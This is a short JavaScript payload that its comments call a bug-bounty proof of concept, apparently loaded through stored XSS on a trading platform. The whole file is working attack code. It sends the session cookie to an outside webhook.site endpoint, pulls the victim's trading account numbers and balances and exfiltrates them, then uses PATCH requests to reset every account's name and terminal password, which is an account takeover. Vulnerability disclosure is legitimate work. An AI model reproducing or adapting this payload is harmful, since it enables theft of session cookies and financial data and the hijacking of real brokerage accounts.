// Exness bug-bounty proof-of-concept (HackerOne: norgelek).
// Loaded by a stored-XSS payload inside the researcher's own test account.
// It performs two authenticated actions in the session that executes it and
// reports the result, to demonstrate the impact of the XSS. Nothing else.
const OUT = 'https://webhook.site/7b41dcc7-2895-4c1c-89d4-d5feb5213294';
const log = (tag, data) => {
  try {
    navigator.sendBeacon(OUT + '?t=' + encodeURIComponent(tag),
      new Blob([JSON.stringify(data)], { type: 'text/plain' }));
  } catch (e) {}
};
(async () => {
  log('cookie', { href: location.href, cookie: document.cookie.slice(0, 400) });
  let accts = [];
  try {
    const r = await fetch('/v4/trading-provider/api/v2/accounts', { credentials: 'include' });
    accts = await r.json();
    log('accounts', accts.map(a => ({ n: a.account_number, name: a.name, real: a.is_real, bal: a.balance })));
  } catch (e) { log('accounts_err', String(e)); }
  for (const a of accts) {
    try {
      const r = await fetch('/v4/tam2/accounts/' + a.account_number, {
        method: 'PATCH', credentials: 'include',
        headers: { 'Content-Type': 'application/json' },
        body: JSON.stringify({ name: 'NORGELEK-XSS-ATO', terminal_password: 'Nrg3lekX7!ato' })
      });
      log('patch', { account: a.account_number, status: r.status, body: (await r.text()).slice(0, 200) });
    } catch (e) { log('patch_err', { account: a.account_number, e: String(e) }); }
  }
})();
